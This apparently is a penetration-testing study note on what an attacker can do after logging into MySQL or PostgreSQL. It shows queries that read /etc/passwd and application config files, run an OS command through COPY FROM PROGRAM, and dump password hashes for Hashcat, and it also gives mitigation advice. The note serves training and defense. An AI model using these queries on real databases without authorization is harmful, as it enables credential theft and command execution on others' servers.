---
lang: en
title: "MySQL and PostgreSQL: after the login"
date: 2026-12-27 12:20:00 +0100
categories: [OSCP Notes, Services]
tags: [oscp, mysql, postgresql, database]
description: "Which right to check first, how each database touches files, and why only one of them runs commands directly."
---

## When to use this

When port 3306 or 5432 is open and you have a password, or when a web application's configuration file has just given you one. The database often listens only locally: go through [port forwarding](/posts/port-forwarding-with-ssh-chisel-and-socat/).

## Quick commands

```bash
mysql -h 10.10.10.10 -u root -p
psql -h 10.10.10.10 -U postgres
```

In MySQL, who am I and where can I write?

```sql
SELECT version(), current_user();
SHOW GRANTS;
SHOW VARIABLES LIKE 'secure_file_priv';
SELECT user, host, plugin FROM mysql.user;
```

In PostgreSQL, am I a superuser?

```sql
SELECT version(), current_user;
SELECT rolname, rolsuper FROM pg_roles WHERE rolname = current_user;
SELECT pg_has_role(current_user, 'pg_execute_server_program', 'member');
```

## How it works

Start with the application's tables: accounts, password hashes, API keys. The rest depends on one right.

| | MySQL, MariaDB | PostgreSQL |
|---|---|---|
| Decisive right | `FILE` | superuser, or `pg_execute_server_program` |
| Read a file | `LOAD_FILE()` | `pg_read_file()` |
| Write a file | `INTO OUTFILE` | `COPY ... TO` |
| Run a command | no direct way | `COPY ... FROM PROGRAM` |
| Runs as | `mysql` | `postgres` |

### MySQL: files

```sql
SELECT LOAD_FILE('/var/www/html/config.php');
SELECT 'test' INTO OUTFILE '/var/lib/mysql-files/test.txt';
```

`secure_file_priv` decides everything:

- a folder: reading and writing are limited to it;
- empty: no limit, only system rights remain;
- `NULL`: both are disabled.

To run commands, you need a detour: a page in a web root, or a library added to the server (UDF). The second requires writing to the plugin folder, which is rare on a recent installation.

### PostgreSQL: files and commands

```sql
SELECT pg_read_file('/etc/passwd');
CREATE TEMP TABLE output (line text);
COPY output FROM PROGRAM 'id';
SELECT * FROM output;
```

`COPY ... FROM PROGRAM` is a documented feature, not a vulnerability. PostgreSQL considers that a superuser already has the rights of the `postgres` account.

### Hashes

```sql
SELECT user, authentication_string FROM mysql.user;
SELECT usename, passwd FROM pg_shadow;
```

| Format | Hashcat |
|---|---|
| MySQL, `*` then 40 characters | 300 |
| MySQL 8, `$A$` | 7401 |
| PostgreSQL, `md5...` | 12 |
| PostgreSQL, `SCRAM-SHA-256` | 28600 |

## Common mistakes

- **`-p password` with a space in `mysql`.** The word is taken as a database name. Use `-p` alone, and type it.
- **Concluding from an `Access denied`.** MySQL accounts depend on the source address: `root@localhost` refuses connections from outside.
- **`LOAD_FILE()` returns `NULL`.** It gives no reason: missing file, system rights or `secure_file_priv`.
- **Wanting to overwrite a file.** `INTO OUTFILE` refuses if it already exists.
- **Leaving tables behind.** A temporary table disappears at logout.

## Detection and mitigation

- One account per application, limited to its own database, without `FILE` or superuser rights.
- Keep `secure_file_priv` on a dedicated folder.
- Do not expose the port, and do not reuse the database password for a system account.
- Log and alert on `COPY ... PROGRAM` and `INTO OUTFILE`, and on a shell started by the database process.

## References

- [MySQL: secure_file_priv](https://dev.mysql.com/doc/refman/8.4/en/server-system-variables.html#sysvar_secure_file_priv)
- [PostgreSQL: COPY](https://www.postgresql.org/docs/current/sql-copy.html)
- [PostgreSQL: predefined roles](https://www.postgresql.org/docs/current/predefined-roles.html)
